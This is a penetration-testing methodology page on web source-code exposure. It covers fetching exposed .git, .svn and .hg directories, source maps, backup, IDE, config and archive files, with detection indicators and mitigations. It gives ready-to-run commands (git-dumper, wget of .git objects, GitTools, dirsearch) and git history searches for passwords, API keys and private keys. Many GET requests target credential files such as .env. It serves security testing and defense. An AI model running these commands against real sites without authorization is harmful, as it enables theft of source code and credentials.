# Source Code Exposure

> **OWASP Mapping:** WSTG-INFO-05 — Identify Application Entry Points
> **OWASP Top 10:** A05:2021 — Security Misconfiguration
> **CWE:** CWE-540 — Inclusion of Sensitive Information in Source Code
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

Source code exposure occurs when application source files, version control directories, backup files, or configuration files are accessible through the web server. This is a high-impact finding because source code access transforms black-box testing into white-box analysis, revealing authentication logic, hardcoded credentials, API keys, encryption implementations, business logic, and every vulnerability in the codebase.

The most critical variant is exposed version control directories (`.git`, `.svn`), which allow full repository reconstruction including commit history -- potentially revealing credentials that were "removed" in later commits but remain in git history. Configuration files (`.env`, `web.config`) often contain production secrets in plaintext.

Detection risk for the attacker is Low because these are simple GET requests to predictable paths that blend with normal browsing traffic. Automated scanners routinely check for these files, making discovery trivial.

## Technical Deep-Dive

### Git Directory Exposure

The `.git` directory contains the entire repository history. Even if directory listing is disabled, individual files can be accessed.

**Initial Detection:**
```
GET /.git/config HTTP/1.1
GET /.git/HEAD HTTP/1.1
GET /.git/index HTTP/1.1
```

A `/.git/HEAD` response like `ref: refs/heads/main` confirms git exposure.

`/.git/config` reveals remote repository URLs:
```ini
[core]
    repositoryformatversion = 0
    filemode = true
[remote "origin"]
    url = https://github.com/company/private-repo.git
    fetch = +refs/heads/*:refs/remotes/origin/*
[user]
    name = developer@company.com
```

**Full Repository Reconstruction with git-dumper:**
```bash
# Install
pip3 install git-dumper

# Dump the repository
git-dumper https://target.com/.git/ ./output-dir

# Browse reconstructed source
cd output-dir
git log --oneline
git log --all --diff-filter=D -- "*.env"    # Find deleted sensitive files
git log -p --all -S "password"               # Search all history for passwords
git log -p --all -S "API_KEY"                # Search for API keys
git log -p --all -S "BEGIN RSA"              # Search for private keys
```

**Manual Reconstruction (when git-dumper fails):**
```bash
# Download .git/index to get file listing
wget https://target.com/.git/index
# Parse with gin (git index parser) or manually

# Download objects referenced in index
wget https://target.com/.git/objects/ab/cdef1234567890...

# Download pack files
wget https://target.com/.git/objects/pack/pack-*.idx
wget https://target.com/.git/objects/pack/pack-*.pack
```

**GitTools for Comprehensive Extraction:**
```bash
git clone https://github.com/internetwache/GitTools
# Dumper - downloads .git directory
./GitTools/Dumper/gitdumper.sh https://target.com/.git/ output
# Extractor - rebuilds source from downloaded objects
./GitTools/Extractor/extractor.sh output extracted
# Finder - searches for .git exposure across targets
./GitTools/Finder/gitfinder.py -i targets.txt
```

### SVN Directory Exposure

```
GET /.svn/entries HTTP/1.1
GET /.svn/wc.db HTTP/1.1
```

The `wc.db` file is a SQLite database containing full repository metadata:
```bash
sqlite3 wc.db "SELECT local_relpath, checksum FROM NODES;"
# Reveals all file paths and their checksums for downloading
```

SVN pristine copies (original file content):
```
GET /.svn/pristine/ab/abcdef1234567890.svn-base HTTP/1.1
```

### Mercurial (.hg) Exposure

```
GET /.hg/store/data HTTP/1.1
GET /.hg/store/00manifest.i HTTP/1.1
GET /.hg/dirstate HTTP/1.1
```

### Source Map Files

JavaScript source maps (`.js.map`) contain the original, unminified source code:

```
GET /static/js/main.abc123.js.map HTTP/1.1
GET /assets/app.min.js.map HTTP/1.1
GET /dist/bundle.js.map HTTP/1.1
```

**Finding Source Maps:**

Check the last line of minified JavaScript files for the `sourceMappingURL` directive:
```javascript
//# sourceMappingURL=app.min.js.map
//# sourceMappingURL=https://cdn.example.com/maps/app.js.map
```

Or check the HTTP header:
```
SourceMap: /path/to/file.js.map
X-SourceMap: /path/to/file.js.map
```

**Extracting Source from Maps:**
```bash
# Install
npm install -g shuji

# Extract original source files
shuji app.min.js.map -o ./extracted-source/
```

Source maps reveal: React/Angular/Vue component logic, API endpoint definitions, authentication flows, admin panel code, and business logic implemented client-side.

### Backup Files

Web servers may serve backup files created by editors, deployment scripts, or administrators:

```
GET /index.php.bak HTTP/1.1
GET /config.php.old HTTP/1.1
GET /web.config.orig HTTP/1.1
GET /index.php~ HTTP/1.1
GET /index.php.save HTTP/1.1
GET /index.php.swp HTTP/1.1
GET /.index.php.swp HTTP/1.1
GET /settings.py.copy HTTP/1.1
GET /app.js.bk HTTP/1.1
GET /database.yml.dist HTTP/1.1
GET /config.inc.php.sample HTTP/1.1
```

**Vim Swap Files:**

Vim creates swap files with predictable names:
- `.filename.swp` (first swap)
- `.filename.swo` (second swap)
- `.filename.swn` (third swap)

Recovery: `vim -r .config.php.swp` recovers the original file content.

**Emacs Backup Files:**
- `filename~` (tilde suffix)
- `#filename#` (auto-save)

### IDE and Project Files

```
GET /.idea/workspace.xml HTTP/1.1       -- IntelliJ IDEA
GET /.idea/datasources.xml HTTP/1.1     -- Database connections with credentials
GET /.idea/deployment.xml HTTP/1.1      -- Deployment server details
GET /.vscode/settings.json HTTP/1.1     -- VS Code settings
GET /.vscode/launch.json HTTP/1.1       -- Debug configuration with env variables
GET /.project HTTP/1.1                  -- Eclipse project
GET /.classpath HTTP/1.1                -- Java classpath
GET /nbproject/project.properties HTTP/1.1  -- NetBeans
```

`.idea/datasources.xml` often contains database credentials:
```xml
<data-source name="Production DB">
  <jdbc-url>jdbc:postgresql://10.0.1.50:5432/production</jdbc-url>
  <user-name>db_admin</user-name>
  <password-hash>base64encodedpassword</password-hash>
</data-source>
```

### Configuration Files

```
GET /.env HTTP/1.1                      -- Environment variables (Laravel, Node.js, Python)
GET /web.config HTTP/1.1                -- ASP.NET configuration
GET /.htaccess HTTP/1.1                 -- Apache configuration
GET /nginx.conf HTTP/1.1                -- Nginx configuration
GET /server.xml HTTP/1.1                -- Tomcat configuration
GET /WEB-INF/web.xml HTTP/1.1           -- Java web application descriptor
GET /WEB-INF/applicationContext.xml HTTP/1.1  -- Spring configuration
GET /config/database.yml HTTP/1.1       -- Rails database config
GET /conf/application.conf HTTP/1.1     -- Play Framework config
GET /appsettings.json HTTP/1.1          -- ASP.NET Core configuration
GET /application.properties HTTP/1.1    -- Spring Boot configuration
GET /application.yml HTTP/1.1           -- Spring Boot YAML config
```

**`.env` File Content Example:**
```
APP_KEY=base64:randomkeyhere==
DB_HOST=10.0.1.50
DB_DATABASE=production
DB_USERNAME=app_user
DB_PASSWORD=Pr0d_P@ssw0rd!
REDIS_HOST=10.0.1.51
AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
STRIPE_SECRET_KEY=sk_live_abc123
MAIL_PASSWORD=smtp_password
JWT_SECRET=supersecretjwtkey
```

### Package Manager Files

```
GET /composer.json HTTP/1.1             -- PHP dependencies
GET /composer.lock HTTP/1.1             -- Exact PHP dependency versions
GET /package.json HTTP/1.1              -- Node.js dependencies
GET /package-lock.json HTTP/1.1         -- Exact Node.js versions
GET /yarn.lock HTTP/1.1                 -- Yarn lock file
GET /Gemfile HTTP/1.1                   -- Ruby dependencies
GET /Gemfile.lock HTTP/1.1              -- Exact Ruby versions
GET /requirements.txt HTTP/1.1          -- Python dependencies
GET /Pipfile HTTP/1.1                   -- Python Pipenv
GET /go.mod HTTP/1.1                    -- Go modules
GET /pom.xml HTTP/1.1                   -- Java Maven
GET /build.gradle HTTP/1.1              -- Java Gradle
```

These files reveal: exact dependency versions (for CVE matching), private registry URLs, internal package names, and development dependencies.

### DS_Store Files

macOS `.DS_Store` files contain directory listing information:
```
GET /.DS_Store HTTP/1.1
```

**Parsing DS_Store:**
```bash
pip install ds-store
python -c "from ds_store import DSStore; [print(r.filename) for r in DSStore.open('.DS_Store')]"
```

### Archive Files

```
GET /backup.zip HTTP/1.1
GET /backup.tar.gz HTTP/1.1
GET /site-backup.zip HTTP/1.1
GET /www.tar.gz HTTP/1.1
GET /dump.sql HTTP/1.1
GET /database.sql.gz HTTP/1.1
GET /db-backup.sql HTTP/1.1
GET /export.csv HTTP/1.1
GET /data.xlsx HTTP/1.1
```

Also check with the domain name:
```
GET /example.com.zip HTTP/1.1
GET /example.tar.gz HTTP/1.1
GET /example_backup.sql HTTP/1.1
```

## Detection & Mitigation Awareness

**Burp Suite Techniques:**
- Scanner automatically checks for common source code exposure patterns
- Content Discovery: use built-in wordlists and add custom lists for backup extensions
- Passive Scanner flags: `.git/config` exposure, source map references, backup file headers
- Active Scanner: tests backup file extensions for each discovered file
- Engagement Tools > Find References: locate `sourceMappingURL` directives

**Specialized Tools:**
```bash
# git-dumper: automated .git extraction
git-dumper https://target.com/.git/ output/

# DotGit: browser extension for .git detection
# GitTools: comprehensive suite (Dumper, Extractor, Finder)

# dirsearch: content discovery with backup extensions
dirsearch -u https://target.com -e php,asp,aspx,jsp -w common.txt \
  --suffixes .bak,.old,.orig,.save,.swp,.copy,~

# nuclei: templates for source exposure
nuclei -u https://target.com -t http/exposures/files/
nuclei -u https://target.com -t http/exposures/configs/
```

**Detection Indicators:**
- Sequential requests to `.git/` paths (objects, refs, pack files)
- Requests for files with backup extensions across many paths
- Large downloads from `.git/objects/pack/` paths
- Access to `.env`, `web.config`, or other configuration files

**Common Mitigations to Verify:**
- Web server rules blocking access to hidden directories (`.git`, `.svn`, `.hg`, `.idea`, `.vscode`)
- Rules blocking backup file extensions (`.bak`, `.old`, `.swp`, `.orig`)
- Removal of source maps from production builds (`devtool: false` in webpack)
- Removal of deployment artifacts and test files
- `.gitignore` patterns for sensitive files (does not protect already-committed files)

## Cross-References

- [Content Discovery](../02-reconnaissance/content-discovery.md) - Discovering exposed source code through directory brute-forcing
- [JavaScript Analysis](../02-reconnaissance/javascript-analysis.md) - Source map analysis and client-side code review
- [Metadata Leaks](metadata-leaks.md) - Related information disclosure through metadata

## References

- OWASP Testing Guide: Review Webserver Metafiles for Information Leakage (WSTG-INFO-03)
- OWASP Testing Guide: Enumerate Application Entry Points (WSTG-INFO-05)
- CWE-540: Inclusion of Sensitive Information in Source Code
- CWE-538: Insertion of Sensitive Information into Externally-Accessible File or Directory
- git-dumper: https://github.com/arthaud/git-dumper
- GitTools: https://github.com/internetwache/GitTools
- DS_Store parser: https://github.com/gehaxelt/Python-dsstore
- shuji (source map extractor): https://github.com/nicedoc/shuji
